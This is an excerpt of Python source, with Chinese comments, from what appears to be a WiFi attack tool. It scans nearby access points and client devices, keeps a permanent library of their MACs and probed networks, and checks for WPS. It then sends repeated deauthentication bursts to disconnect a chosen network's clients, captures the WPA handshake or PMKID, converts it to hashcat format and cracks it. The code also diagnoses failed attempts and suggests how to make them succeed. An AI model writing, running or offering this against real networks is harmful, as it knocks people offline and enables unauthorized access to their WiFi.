            r, _, _ = select.select([proc.stdout], [], [], 1.0)
            if r:
                line = proc.stdout.readline()
                if not line:
                    if proc.poll() is not None:
                        break
                    continue
                lines.append(line.rstrip())
                _parse_hashcat_line(line)
            elif proc.poll() is not None:
                break
    finally:
        try:
            proc.wait(timeout=5)
        except Exception:
            proc.kill()
    return "\n".join(lines)


# ============================================================
# 全局状态
# ============================================================
scan_state: Dict[str, Any] = {"status": "idle", "aps": [], "unassociated": [], "started_at": None, "duration": 0}
attack_state: Dict[str, Any] = {"status": "idle", "log": [], "result": None, "target": None}
ACTIVE_ATTACK_STATES = {
    "starting", "scanning_clients", "capturing", "converting",
    "uploading", "cracking",
}
state_lock = threading.Lock()
scan_stop_flag = False

# OUI 厂商数据库
_oui_db = {}
def load_oui_db():
    global _oui_db
    oui_file = "/usr/share/nmap/nmap-mac-prefixes"
    if not os.path.exists(oui_file):
        return
    try:
        with open(oui_file, "r", encoding="utf-8", errors="ignore") as f:
            for line in f:
                line = line.strip()
                if not line or line.startswith("#"):
                    continue
                parts = line.split(None, 1)
                if len(parts) == 2 and len(parts[0]) == 6:
                    _oui_db[parts[0].upper()] = parts[1]
    except Exception:
        pass

def lookup_mac_vendor(mac: str) -> str:
    if not mac or len(mac) < 8:
        return ""
    oui = mac.replace(":", "").replace("-", "")[:6].upper()
    return _oui_db.get(oui, "")

def is_random_mac(mac: str) -> bool:
    try:
        first_byte = int(mac.split(":")[0], 16)
        return (first_byte & 0x02) != 0
    except Exception:
        return False

# 启动时加载 OUI 数据库
load_oui_db()


def log_attack(msg: str):
    with state_lock:
        attack_state["log"].append(f"[{time.strftime('%H:%M:%S')}] {msg}")
        # 保留最近200条
        if len(attack_state["log"]) > 200:
            attack_state["log"] = attack_state["log"][-200:]


# ============================================================
# 扫描引擎
# ============================================================
def channel_to_frequency(channel: str) -> int:
    """信道转中心频率(MHz)。仅覆盖 2.4G/5G（本项目网卡不涉及 6G）。"""
    try:
        ch = int(str(channel).split(";")[0].strip())
    except Exception:
        return 0
    if 1 <= ch <= 13:
        return 2412 + 5 * (ch - 1)
    if ch == 14:
        return 2484
    if 32 <= ch <= 177:
        return 5000 + 5 * ch
    return 0


def build_auth_mode(privacy: str, cipher: str, authentication: str) -> str:
    """拼出 WiGLE 风格的加密描述，例如 [WPA2-PSK-CCMP][ESS]。"""
    p = (privacy or "").strip().upper()
    c = (cipher or "").strip().upper()
    a = (authentication or "").strip().upper()
    if not p and not c and not a:
        return "[OPEN]"
    parts = [x.replace(" ", "-") for x in (p, a, c) if x]
    return "[" + "-".join(parts) + "]"


def parse_csv_line(line: str) -> List[str]:
    """按 CSV 规则解析单行，兼容带逗号/引号的 SSID；失败时退回简单切分。"""
    try:
        return [x.strip() for x in next(csv.reader([line]))]
    except Exception:
        return [x.strip() for x in line.split(",")]


def parse_airodump_csv(csv_file: str):
    """解析 airodump-ng CSV 文件，返回 (aps, stations)"""
    aps = []
    stations = []
    if not os.path.exists(csv_file):
        return aps, stations
    try:
        result = subprocess.run(["sudo", "cat", csv_file], capture_output=True, text=True)
        csv_content = result.stdout
    except Exception:
        return aps, stations
    lines = csv_content.strip().split("\n")
    section = None
    for line in lines:
        if line.startswith("BSSID,"):
            section = "ap"
            continue
        if line.startswith("Station MAC,"):
            section = "station"
            continue
        if not line.strip():
            continue
        parts = parse_csv_line(line)
        if section == "ap" and len(parts) >= 14 and parts[0] and parts[0] != "BSSID":
            bssid = parts[0]
            channel = parts[3] if len(parts) > 3 else ""
            privacy = parts[5] if len(parts) > 5 else ""
            cipher = parts[6] if len(parts) > 6 else ""
            authentication = parts[7] if len(parts) > 7 else ""
            power = parts[8] if len(parts) > 8 else ""
            essid = parts[13] if len(parts) > 13 else ""
            if bssid:
                try:
                    pwr = int(power)
                except Exception:
                    pwr = -99
                def _int_or(v, d=0):
                    try:
                        return int(str(v).strip())
                    except Exception:
                        return d
                aps.append({
                    "bssid": bssid, "essid": essid,
                    "channel": channel, "frequency": channel_to_frequency(channel),
                    "speed": parts[4] if len(parts) > 4 else "",
                    "privacy": privacy, "cipher": cipher, "authentication": authentication,
                    "auth_mode": build_auth_mode(privacy, cipher, authentication),
                    "power": pwr, "rssi": pwr, "best_rssi": pwr, "last_rssi": pwr,
                    "beacons": _int_or(parts[9] if len(parts) > 9 else 0),
                    "ivs": _int_or(parts[10] if len(parts) > 10 else 0),
                    "lan_ip": parts[11] if len(parts) > 11 else "",
                    "id_length": parts[12] if len(parts) > 12 else "",
                    "key": parts[14] if len(parts) > 14 else "",
                    "ap_first_seen": parts[1] if len(parts) > 1 else "",
                    "ap_last_seen": parts[2] if len(parts) > 2 else "",
                    "vendor": lookup_mac_vendor(bssid),
                    "type": "WIFI",
                    "clients": [],
                })
        elif section == "station" and len(parts) >= 6 and parts[0] and parts[0] != "Station MAC":
            sta_mac = parts[0].strip()
            # 本机 airodump 的 Station 段: MAC, First, Last, Power, #Packets, BSSID, Probed ESSIDs
            sta_power = parts[3] if len(parts) > 3 else ""
            sta_packets = parts[4] if len(parts) > 4 else "0"
            sta_bssid = str(parts[5] if len(parts) > 5 else "").strip()
            sta_first = parts[1] if len(parts) > 1 else ""
            sta_last = parts[2] if len(parts) > 2 else ""
            # Probed ESSIDs 可能是逗号分隔的多个字段，也可能被引号包住
            probed_items = []
            for part in parts[6:]:
                for item in str(part).split(","):
                    item = item.strip()
                    if item and item not in probed_items:
                        probed_items.append(item)
            try:
                sta_pwr = int(sta_power)
            except Exception:
                sta_pwr = -99
            try:
                sta_pkts = int(sta_packets)
            except Exception:
                sta_pkts = 0
            assoc = bool(sta_bssid) and sta_bssid.lower() not in ("(not associated)", "not associated")
            stations.append({
                "mac": sta_mac,
                "power": sta_pwr,
                "packets": sta_pkts,
                "bssid": sta_bssid if assoc else "",
                "association": "associated" if assoc else "none",
                "raw_bssid": sta_bssid,
                "sta_first_seen": sta_first,
                "sta_last_seen": sta_last,
                "probed_essids": probed_items,
                "vendor": lookup_mac_vendor(sta_mac),
                "is_random": is_random_mac(sta_mac),
            })
    return aps, stations


# ---- WPS 检测（对 airodump 同时输出的 pcap 跑 wash 离线解析） ----
_wps_cache: Dict[str, Any] = {}
_wps_busy = False


def _probe_wps_async(pcap_file: str):
    """wash 放到后台线程跑，避免卡住扫描刷新"""
    global _wps_busy
    if _wps_busy:
        return
    _wps_busy = True
    try:
        probe_wps(pcap_file)
    finally:
        _wps_busy = False


def parse_wash_json(text: str) -> Dict[str, Any]:
    out: Dict[str, Any] = {}
    for line in (text or "").splitlines():
        line = line.strip()
        if not line.startswith("{"):
            continue
        try:
            j = json.loads(line)
        except Exception:
            continue
        bssid = str(j.get("bssid") or "").lower()
        if not bssid:
            continue
        ver = j.get("wps_version")
        ver_map = {16: "1.0", 32: "2.0"}   # wash 内部版本枚举
        out[bssid] = {
            "wps": True,   # wash 只输出启用了 WPS 的 AP
            "wps_version": ver_map.get(ver, str(ver) if ver else ""),
            "wps_locked": int(j.get("wps_locked") or 0) == 1,
            "wps_device": str(j.get("wps_device_name") or ""),
        }
    return out


def probe_wps(pcap_file: str, timeout: int = 12) -> Dict[str, Any]:
    """把抓包文件复制一份给 wash 解析，返回累计的 WPS 结果缓存"""
    try:
        # airodump-ng 的 pcap 输出实际存为 .cap，两种后缀都兼容
        cand = [pcap_file]
        if pcap_file.endswith(".pcap"):
            cand.append(pcap_file[:-5] + ".cap")
        src = next((p for p in cand if os.path.exists(p) and os.path.getsize(p) > 512), None)
        if not src:
            return _wps_cache
        tmp = "/tmp/wps_probe.cap"
        subprocess.run(["sudo", "cp", src, tmp], capture_output=True)
        subprocess.run(["sudo", "chmod", "644", tmp], capture_output=True)
        r = subprocess.run(["sudo", "wash", "-f", tmp, "-j"],
                           capture_output=True, text=True, timeout=timeout)
        _wps_cache.update(parse_wash_json(r.stdout))
    except Exception:
        pass
    return _wps_cache


def mon_iface(cfg: dict) -> str:
    """当前配置的 monitor 接口名"""
    return (cfg.get("monitor_interface") or "wlan1mon").strip()


def ensure_monitor(cfg: dict) -> str:
    """确保 monitor 接口存在；缺失时尝试创建，全程不动 NetworkManager / wlan0 上网链路"""
    mon = mon_iface(cfg)
    if os.path.exists(f"/sys/class/net/{mon}"):
        return mon
    base = mon[:-3] if mon.endswith("mon") else mon
    try:
        subprocess.run(["sudo", "nmcli", "device", "set", base, "managed", "no"],
                       capture_output=True, timeout=10)
        subprocess.run(["sudo", "airmon-ng", "start", base],
                       capture_output=True, timeout=45)
        if not os.path.exists(f"/sys/class/net/{mon}"):
            subprocess.run(["sudo", "iw", "dev", base, "interface", "add", mon, "type", "monitor"],
                           capture_output=True, timeout=20)
        subprocess.run(["sudo", "ip", "link", "set", mon, "up"], capture_output=True, timeout=10)
    except Exception:
        pass
    return mon


def stop_background_scan(wait_timeout: float = 5.0):
    """攻击前必须独占 monitor：停掉后台连续扫描，否则两个 airodump 会互相抢频道/抢网卡。"""
    global scan_stop_flag
    scan_stop_flag = True
    subprocess.run(["sudo", "pkill", "-f", "airodump-ng"], capture_output=True)
    start = time.time()
    while time.time() - start < wait_timeout:
        r = subprocess.run(["pgrep", "-f", "airodump-ng"], capture_output=True, text=True)
        if not r.stdout.strip():
            break
        time.sleep(0.5)
    with state_lock:
        if scan_state.get("status") in ("scanning", "continuous"):
            scan_state["status"] = "stopped"


def local_wifi_macs(exclude_prefix: str = ""):
    """本机自己的 WiFi MAC（含上网用的 wlan0），攻击时排除，避免把自己踢下线。"""
    macs = set()
    try:
        for name in os.listdir("/sys/class/net"):
            if exclude_prefix and name.startswith(exclude_prefix):
                continue
            base = f"/sys/class/net/{name}"
            if not os.path.exists(f"{base}/wireless"):
                continue
            try:
                with open(f"{base}/address") as f:
                    macs.add(f.read().strip().lower())
            except Exception:
                pass
    except Exception:
        pass
    return macs


def run_scan(duration: int = 20, continuous: bool = False, seed_aps=None, seed_unassoc=None):
    global scan_state, scan_stop_flag
    scan_stop_flag = False
    _wps_cache.clear()
    seed = [dict(a) for a in (seed_aps or []) if isinstance(a, dict) and a.get("bssid")]
    seed_un = [dict(s) for s in (seed_unassoc or []) if isinstance(s, dict) and s.get("mac")]
    with state_lock:
        scan_state = {"status": "scanning", "aps": seed, "unassociated": seed_un,
                      "started_at": time.time(), "duration": duration, "source": "live", "continuous": continuous}
    start_time = scan_state["started_at"]

    try:
        # 攻击进行中不允许同时扫描：同一块 monitor 上两个 airodump 会互相抢频道
        with state_lock:
            _st = attack_state.get("status", "")
            if _st in ACTIVE_ATTACK_STATES or _st.startswith("deauth_round_"):
                scan_state = {"status": "error", "aps": [], "unassociated": [],
                              "error": "攻击进行中，请等攻击结束后再扫描（同一网卡不能同时抓包）",
                              "started_at": start_time, "duration": 0}
                return
        subprocess.run(["sudo", "pkill", "-f", "airodump-ng"], capture_output=True)
        time.sleep(2)

        tmp_prefix = "/tmp/wifiscan_tool"
        # 清掉上一轮的 -01/-02/... 残留，否则 airodump 会新建 -02，wash 找错文件
        subprocess.run(["sudo", "bash", "-c", "rm -f /tmp/wifiscan_tool-*"], capture_output=True)

        config = load_config()
        mon = ensure_monitor(config)
        if not os.path.exists(f"/sys/class/net/{mon}"):
            with state_lock:
                scan_state = {"status": "error", "aps": [], "unassociated": [],
                              "error": f"monitor 接口 {mon} 不存在，请先用启动向导创建",
                              "started_at": start_time, "duration": 0}
            return

        # 分两遍扫：先 2.4G 再 5G。单遍 ab 全频跳频道时每个信道只停留零点几秒，
        # 空闲客户端几乎抓不到（实测 45 秒只看到 1 个，2.4G 单遍能看到 4~7 个）。
        base_duration = duration if duration and duration > 0 else int(config.get("scan_duration", 45))
        bands = [("bg", max(10, int(base_duration * 0.55)), "/tmp/wifiscan_bg"),
                 ("a", max(10, base_duration - max(10, int(base_duration * 0.55))), "/tmp/wifiscan_a")]
        refresh_interval = max(1, int(config.get("scan_refresh", 2)))
        aps_acc: Dict[str, Any] = {}
        st_acc: Dict[str, Any] = {}
        # 继续扫描：把上一轮结果作为起点，不清空已发现的 AP / 客户端 / 未关联设备
        for ap_old in seed:
            k = ap_old["bssid"].lower()
            aps_acc[k] = ap_old
            for c in (ap_old.get("clients") or []):
                mac = (c.get("mac") or "").lower()
                if mac:
                    st_acc[mac] = dict(c)
        for s_old in seed_un:
            mac = str(s_old.get("mac") or "").lower()
            if mac:
                st_acc[mac] = dict(s_old)
        wps_probed = False

        def _merge(aps_new, st_new):
            for a in aps_new:
                k = a["bssid"].lower()
                old = aps_acc.get(k)
                if old is None:
                    aps_acc[k] = a
                    continue
                # 最新一次采样的信号写入 last_rssi，最强值写入 best_rssi
                old["last_rssi"] = a.get("rssi", old.get("last_rssi", -99))
                if a.get("rssi", -99) > old.get("best_rssi", -99):
                    old["best_rssi"] = a["rssi"]
                    old["power"] = a["rssi"]
                if not old.get("essid") and a.get("essid"):
                    old["essid"] = a["essid"]
                for f in ("vendor", "authentication", "auth_mode", "frequency", "speed", "lan_ip", "key", "id_length"):
                    if not old.get(f) and a.get(f):
                        old[f] = a[f]
                old["beacons"] = max(int(old.get("beacons", 0) or 0), int(a.get("beacons", 0) or 0))
                old["ivs"] = max(int(old.get("ivs", 0) or 0), int(a.get("ivs", 0) or 0))
                f1 = [x for x in (old.get("ap_first_seen", ""), a.get("ap_first_seen", "")) if x]
                if f1:
                    old["ap_first_seen"] = min(f1)
                l1 = [x for x in (old.get("ap_last_seen", ""), a.get("ap_last_seen", "")) if x]
                if l1:
                    old["ap_last_seen"] = max(l1)
            for s in st_new:
                st_acc[s["mac"].lower()] = s

        def _publish(elapsed):
            for s in st_acc.values():
                _apply_device_type(s)
            aps_list = list(aps_acc.values())
            for ap in aps_list:
                ap["clients"] = [
                    s for s in st_acc.values()
                    if str(s.get("bssid") or "").lower() == ap["bssid"].lower()
                ]
                ap["client_count"] = len(ap["clients"])
                wps = _wps_cache.get(ap["bssid"].lower())
                ap["wps"] = None if not wps else wps.get("wps")
                ap["wps_version"] = "" if not wps else wps.get("wps_version", "")
                ap["wps_locked"] = None if not wps else wps.get("wps_locked")
                ap["wps_device"] = "" if not wps else wps.get("wps_device", "")
            aps_list.sort(key=lambda x: (x["client_count"] > 0, x["power"]), reverse=True)
            unassoc = [
                s for s in st_acc.values()
                if not str(s.get("bssid") or "").strip()
                or str(s.get("bssid") or "").strip().lower() in ("(not associated)", "not associated")
            ]
            with state_lock:
                scan_state["aps"] = aps_list
                scan_state["unassociated"] = unassoc
                scan_state["station_count"] = len(st_acc)
                scan_state["elapsed"] = int(elapsed)

        band_seq = itertools.cycle(bands) if continuous else bands
        for band, secs, prefix in band_seq:
            if scan_stop_flag:
                break
            subprocess.run(["sudo", "bash", "-c", f"rm -f {prefix}-*"], capture_output=True)
            proc = subprocess.Popen(
                ["sudo", "airodump-ng", mon, "--band", band, "--output-format", "csv,pcap", "-w", prefix],
                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            )
            t0 = time.time()
            while time.time() - t0 < secs:
                if scan_stop_flag:
                    break
                time.sleep(refresh_interval)
                csv_file = f"{prefix}-01.csv"
                subprocess.run(["sudo", "cp", csv_file, csv_file + ".rt"], capture_output=True)
                aps_rt, stations_rt = parse_airodump_csv(csv_file + ".rt")
                _merge(aps_rt, stations_rt)
                if not wps_probed and time.time() - t0 >= min(8, secs):
                    wps_probed = True
                    threading.Thread(target=_probe_wps_async, args=(f"{prefix}-01.cap",), daemon=True).start()
                _publish(time.time() - start_time)
            proc.terminate()
            try:
                proc.wait(timeout=5)
            except Exception:
                proc.kill()
            time.sleep(1)
            _merge(*parse_airodump_csv(f"{prefix}-01.csv"))

        _publish(time.time() - start_time)
        aps = list(aps_acc.values())
        stations = list(st_acc.values())
        unassoc = [
            s for s in stations
            if not str(s.get("bssid") or "").strip()
            or str(s.get("bssid") or "").strip().lower() in ("(not associated)", "not associated")
        ]

        aps.sort(key=lambda x: (x["client_count"] > 0, x["power"]), reverse=True)

        # 保存扫描结果到历史记录（用开始时间做文件名，记录开始/结束时间和真实时长）
        actual_duration = int(time.time() - start_time)
        # 写入永久 WiFi 资源库（每次扫描一条记录，累计客户端与 Probe 历史）
        try:
            record_scan_to_library(aps, start_time, actual_duration, stations=stations)
        except Exception:
            pass
        started_str = time.strftime("%Y-%m-%d %H:%M:%S", time.localtime(start_time))
        ended_str = time.strftime("%Y-%m-%d %H:%M:%S")
        scan_ts = time.strftime("%Y%m%d_%H%M%S", time.localtime(start_time))
        scan_file = SCANS_DIR / f"scan_{scan_ts}.json"
        scan_record = {
            "timestamp": ended_str,
            "started_at": started_str,
            "ended_at": ended_str,
            "duration": actual_duration,
            "ap_count": len(aps),
            "aps": aps,
            "unassociated": unassoc,
        }
        try:
            with open(scan_file, "w", encoding="utf-8") as f:
                json.dump(scan_record, f, ensure_ascii=False, indent=2)
        except Exception:
            pass

        with state_lock:
            scan_state = {"status": "done", "aps": aps, "unassociated": unassoc,
                          "started_at": start_time, "duration": actual_duration,
                          "source": "live", "scan_file": scan_file.name}
    except Exception as e:
        with state_lock:
            scan_state = {"status": "error", "aps": [], "unassociated": [], "error": str(e),
                          "started_at": start_time, "duration": int(time.time() - start_time)}


# ============================================================
# 攻击引擎
# ============================================================
def _run_cmd(cmd, timeout=60):
    try:
        return subprocess.run(cmd, capture_output=True, text=True, timeout=timeout)
    except Exception:
        return None


def analyze_capture(cap_file: str, bssid: str, station_count: int = 0, client_macs: Optional[list] = None):
    """统计抓包里的真实内容，用于解释攻击为什么失败（尤其是 EAPOL 缺什么）。"""
    client_macs = client_macs or []
    diag = {
        "cap_file": cap_file, "cap_size": 0, "packets": 0,
        "eapol_total": 0, "eapol_from_ap": 0, "eapol_from_sta": 0,
        "station_count": station_count, "clients": client_macs[:6],
        "hash_total": 0, "pmkid": 0, "eapol_hash": 0, "hc_notes": [],
    }
    try:
        if os.path.exists(cap_file):
            diag["cap_size"] = os.path.getsize(cap_file)
    except Exception:
        pass

    r = _run_cmd(["sudo", "tshark", "-r", cap_file, "-Y", "wlan",
                  "-T", "fields", "-e", "frame.number"], timeout=60)
    if r and r.stdout:
        diag["packets"] = len([x for x in r.stdout.split("\n") if x.strip()])

    r = _run_cmd(["sudo", "tshark", "-r", cap_file, "-Y", "eapol",
                  "-T", "fields", "-e", "wlan.sa", "-e", "wlan.da"], timeout=60)
    if r and r.stdout:
        b = bssid.lower()
        for line in r.stdout.split("\n"):
            if not line.strip():
                continue
            parts = line.split("\t")
            sa = (parts[0] if len(parts) > 0 else "").lower()
            da = (parts[1] if len(parts) > 1 else "").lower()
            diag["eapol_total"] += 1
            if sa == b:
                diag["eapol_from_ap"] += 1
            elif da == b:
                diag["eapol_from_sta"] += 1

    # 用 hcxpcapngtool 判定是否真能产出 22000 哈希（PMKID 为 WPA*01，EAPOL 为 WPA*02）
    hash_out = "/tmp/wifi_diag.22000"
    _run_cmd(["sudo", "rm", "-f", hash_out], timeout=10)
    r = _run_cmd(["sudo", "hcxpcapngtool", "-o", hash_out, cap_file], timeout=90)
    if r:
        for line in (r.stdout + "\n" + r.stderr).split("\n"):
            s = line.strip()
            low = s.lower()
            if ("missing frames" in low or "no hashes" in low or
                    "not contain" in low or "written to hash" in low):
                if s not in diag["hc_notes"] and len(diag["hc_notes"]) < 4:
                    diag["hc_notes"].append(s)
    rr = _run_cmd(["sudo", "cat", hash_out], timeout=20)
    if rr and rr.stdout:
        for line in rr.stdout.split("\n"):
            if line.startswith("WPA*01*"):
                diag["pmkid"] += 1
                diag["hash_total"] += 1
            elif line.startswith("WPA*02*"):
                diag["eapol_hash"] += 1
                diag["hash_total"] += 1
    return diag


def _watch_airodump(pipe, flag_path: str):
    """逐行读 airodump 的输出，只记「WPA handshake」标志，避免把几 MB/s 的屏幕刷新写进文件。"""
    try:
        for line in iter(pipe.readline, b""):
            if b"WPA handshake" in line:
                try:
                    with open(flag_path, "w") as f:
                        f.write("1")
                except Exception:
                    pass
    except Exception:
        pass
    finally:
        try:
            pipe.close()
        except Exception:
            pass


def eapol_counts(cap_file: str, bssid: str):
    """返回 (总帧, AP→STA, STA→AP)。只有两个方向都有帧才算真正握手。"""
    total = ap = sta = 0
    if not os.path.exists(cap_file):
        return total, ap, sta
    r = _run_cmd(["sudo", "tshark", "-r", cap_file, "-Y", "eapol",
                  "-T", "fields", "-e", "wlan.sa", "-e", "wlan.da"], timeout=60)
    if not r or not r.stdout:
        return total, ap, sta
    b = bssid.lower()
    for line in r.stdout.split("\n"):
        if not line.strip():
            continue
        parts = line.split("\t")
        sa = (parts[0] if len(parts) > 0 else "").lower()
        da = (parts[1] if len(parts) > 1 else "").lower()
        total += 1
        if sa == b:
            ap += 1
        elif da == b:
            sta += 1
    return total, ap, sta


def eapol_peer(cap_file: str, bssid: str):
    """从 AP 发出的 EAPOL 帧里取对端 STA 的 MAC（用于精准 deauth 扫描漏掉的客户端）。"""
    if not os.path.exists(cap_file):
        return ""
    r = _run_cmd(["sudo", "tshark", "-r", cap_file, "-Y", "eapol",
                  "-T", "fields", "-e", "wlan.sa", "-e", "wlan.da"], timeout=60)
    if not r or not r.stdout:
        return ""
    b = bssid.lower()
    for line in r.stdout.split("\n"):
        if not line.strip():
            continue
        parts = line.split("\t")
        sa = (parts[0] if len(parts) > 0 else "").lower()
        da = (parts[1] if len(parts) > 1 else "").lower()
        if sa == b and da and da != "ff:ff:ff:ff:ff:ff":
            return da
    return ""


def build_attack_failure(diag: dict):
    """把统计翻译成「为什么失败」+「EAPOL 到底缺什么」。"""
    reasons = []
    missing = []
    summary = (
        f"抓包 {diag['packets']} 帧，EAPOL {diag['eapol_total']} 帧"
        f"（AP→客户端 {diag['eapol_from_ap']}，客户端→AP {diag['eapol_from_sta']}），"
        f"关联客户端 {diag['station_count']}，PMKID {diag['pmkid']} 条，"
        f"可用 hc22000 哈希 {diag['hash_total']} 条。"
    )

    if diag["packets"] == 0:
        reasons.append("抓包文件里 0 个 802.11 帧：monitor 接口不在目标频道、接口未 up，或 airodump 没真正启动。")

    if diag["eapol_total"] == 0:
        if diag["station_count"] == 0:
            reasons.append("目标 AP 当前 0 个关联客户端：deauth 没有可踢对象，AP 不会自己发起 4 次握手，所以抓不到 EAPOL。")
        else:
            reasons.append(f"有 {diag['station_count']} 个关联客户端，但 deauth 后完全没有 EAPOL：客户端没重连，或 deauth 被 PMF/802.11w 忽略。")
        reasons.append("EAPOL 帧 0 个：完全没有 4 次握手流量。")
        missing.append("M1 + M2（同一 AP/客户端，至少 2 帧）：现在 0 帧")
        missing.append("或 M1 携带的 PMKID：现在 0 条")
    else:
        if diag["eapol_from_ap"] > 0 and diag["eapol_from_sta"] == 0:
            reasons.append(
                f"只抓到 AP 发出的 {diag['eapol_from_ap']} 帧 M1/M3，没有客户端回传的 M2/M4："
                "客户端没有被踢下线重连（或使用了 PMF 忽略 deauth），握手无法配对。"
            )
            missing.append("客户端→AP 的 M2/M4：0 帧（需要它回连才会产生）")
        elif diag["eapol_from_ap"] == 0 and diag["eapol_from_sta"] > 0:
            reasons.append("只看到客户端回传的 M2/M4，没有 AP 发出的 M1/M3：抓包可能漏了握手开头。")
            missing.append("AP→客户端方向的 M1/M3：0 帧")
        if diag["eapol_total"] < 2:
            missing.append(f"握手帧不完整：只有 {diag['eapol_total']} 帧，至少需要 M1+M2 两帧")

    if diag["pmkid"] == 0 and diag["eapol_total"] > 0:
        missing.append("PMKID：0 条（M1 里没带 PMKID，或根本没抓到 M1）")
    if diag["hash_total"] == 0:
        missing.append("可用的 hc22000 哈希：0 条")

    advice = [
        "确认目标 AP 下至少有 1 台真实设备在线（手机/电视/摄像头），没有客户端就无法产生 4 次握手。",
        "把 deauth 轮数调到 5~8、每轮 15~20 帧，并延长等待到 25 秒，给客户端重连留时间。",
        "确认抓包频道与目标 AP 实际频道一致（2.4G/5G 同名 AP 的 BSSID 不同）。",
        "若客户端支持 PMF/802.11w，deauth 会被忽略；这种 AP 只能等自然重连或用 PMKID 主动抓取。",
    ]

    if diag["hc_notes"]:
        missing.append("hcxpcapngtool 判定：" + "；".join(diag["hc_notes"][:3]))

    return {
        "error": reasons[0] if reasons else summary,
        "reasons": reasons,
        "missing": missing,
        "advice": advice,
        "summary": summary,
        "diagnosis": diag,
    }


def run_attack(bssid: str, channel: int, essid: str, params: Optional[dict] = None):
    params = params or {}
    global attack_state
    with state_lock:
        attack_state = {"status": "starting", "log": [], "result": None, "target": {"bssid": bssid, "channel": channel, "essid": essid}}

    client_mac = None
    try:
        config = load_config()
        # 攻击必须独占 monitor：后台连续扫描的 airodump 会和攻击抓包抢频道
        log_attack("停止后台扫描，独占 monitor 接口...")
        stop_background_scan()
        mon = ensure_monitor(config)
        if not os.path.exists(f"/sys/class/net/{mon}"):
            raise RuntimeError(f"monitor 接口 {mon} 不存在，请先用启动向导创建")

        # 先把 monitor 固定到目标频道，减少切频道丢包
        subprocess.run(["sudo", "iw", "dev", mon, "set", "channel", str(channel)],
                       capture_output=True, timeout=15)

        # ---- 阶段1: 找关联客户端（优先复用刚才扫描结果，省 15 秒） ----
        with state_lock:
            attack_state["status"] = "scanning_clients"
        log_attack(f"目标: {essid} ({bssid}) 频道 {channel}")

        station_macs = []
        cache_age = time.time() - (scan_state.get("started_at") or 0)
        with state_lock:
            if cache_age <= 120:
                for ap in (scan_state.get("aps") or []):
                    if (ap.get("bssid") or "").lower() == bssid.lower():
                        station_macs = [c.get("mac") for c in (ap.get("clients") or []) if c.get("mac")]
                        break
        if station_macs:
            log_attack(f"复用 {int(cache_age)} 秒前的扫描结果，发现 {len(station_macs)} 个关联客户端: {', '.join(station_macs[:5])}")
        else:
            log_attack("扫描目标频道，寻找关联客户端（15 秒）...")
            tmp_prefix = "/tmp/wifi_attack_scan"
            subprocess.run(["sudo", "rm", "-f", f"{tmp_prefix}-01.csv"], capture_output=True)
            proc = subprocess.Popen(
                ["sudo", "airodump-ng", mon, "-c", str(channel), "--bssid", bssid,
                 "--output-format", "csv", "-w", tmp_prefix],
                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            )
            time.sleep(15)
            proc.terminate()
            try:
                proc.wait(timeout=5)
            except Exception:
                proc.kill()
            time.sleep(2)

            csv_file = f"{tmp_prefix}-01.csv"
            if os.path.exists(csv_file):
                result = subprocess.run(["sudo", "cat", csv_file], capture_output=True, text=True)
                lines = result.stdout.strip().split("\n")
                in_station = False
                for line in lines:
                    if line.startswith("Station MAC,"):
                        in_station = True
                        continue
                    if in_station and line.strip():
                        parts = [x.strip() for x in line.split(",")]
                        if len(parts) >= 6 and parts[0] and parts[5].upper() == bssid.upper():
                            station_macs.append(parts[0])

        # 排除本机自己的 WiFi MAC（wlan0 就是上网/SSH 链路，不能拿它做 deauth 目标）
        own_macs = local_wifi_macs(mon)
        skipped = [m for m in station_macs if m.lower() in own_macs]
        if skipped:
            station_macs = [m for m in station_macs if m.lower() not in own_macs]
            log_attack(f"跳过本机 MAC（保护 SSH/上网链路）: {', '.join(skipped[:3])}")

        station_count = len(station_macs)
        if station_macs:
            client_mac = station_macs[0]
            log_attack(f"找到 {station_count} 个关联客户端: {', '.join(station_macs[:5])}")
        else:
            log_attack("未找到关联客户端，将使用广播 deauth（效果可能较差）")

        # ---- 阶段2: 抓包 + 多轮 deauth ----
        with state_lock:
            attack_state["status"] = "capturing"
        log_attack("启动抓包...")

        cap_prefix = "/tmp/wifi_attack_cap"
        flag_file = "/tmp/wifi_attack_hs.flag"
        subprocess.run(["sudo", "rm", "-f", f"{cap_prefix}-01.cap", flag_file], capture_output=True)

        proc = subprocess.Popen(
            ["sudo", "airodump-ng", mon, "-c", str(channel), "--bssid", bssid,
             "-w", cap_prefix, "--output-format", "cap"],
            stdout=subprocess.PIPE, stderr=subprocess.DEVNULL,
            preexec_fn=os.setsid, bufsize=1,
        )
        threading.Thread(target=_watch_airodump, args=(proc.stdout, flag_file), daemon=True).start()
        time.sleep(5)

        rounds = int(config.get("deauth_rounds", 3))
        frames = int(config.get("deauth_frames", 10))
        wait_time = int(config.get("deauth_wait", 18))

        got_handshake = False
        for r in range(1, rounds + 1):
            with state_lock:
                attack_state["status"] = f"deauth_round_{r}"
            log_attack(f"第 {r}/{rounds} 轮 deauth（{frames} 帧）...")

            if client_mac:
                subprocess.run(
                    ["sudo", "aireplay-ng", "--deauth", str(frames),
                     "-a", bssid, "-c", client_mac, mon],
                    capture_output=True, timeout=30,
                )
            else:
                subprocess.run(
                    ["sudo", "aireplay-ng", "--deauth", str(frames), "-a", bssid, mon],
                    capture_output=True, timeout=30,
                )

            log_attack(f"等待客户端重连（最多 {wait_time} 秒，每 2 秒检查一次握手标志）...")
            cap_file = f"{cap_prefix}-01.cap"
            waited = 0
            eapol_count = 0
            while waited < wait_time:
                time.sleep(2)
                waited += 2
                # airodump 的输出由看门线程逐行过滤，这里只看标志文件是否存在
                if os.path.exists(flag_file):
                    got_handshake = True
                    log_attack(f"抓到握手（airodump 已标记 WPA handshake，第 {waited} 秒），停止后续 deauth。")
                    break
            if got_handshake:
                break
            # 本轮没抓到，再统计一次帧数用于日志/诊断（每轮只跑一次 tshark）
            total, from_ap, from_sta = eapol_counts(cap_file, bssid)
            eapol_count = total
            if not client_mac and from_ap > 0:
                peer = eapol_peer(cap_file, bssid)
                if peer:
                    client_mac = peer
                    log_attack(f"从 AP 的 M1 帧里发现客户端 MAC: {client_mac}（下一轮改为精准 deauth）")
            log_attack(f"本轮结束，EAPOL {eapol_count} 帧（AP→STA {from_ap}，STA→AP {from_sta}，尚未形成握手）")

        log_attack("停止抓包...")
        try:
            os.killpg(os.getpgid(proc.pid), 15)
            proc.wait(timeout=5)
        except Exception:
            try:
                os.killpg(os.getpgid(proc.pid), 9)
            except Exception:
                pass
        time.sleep(2)

        # 最终确认（同样要求双向）
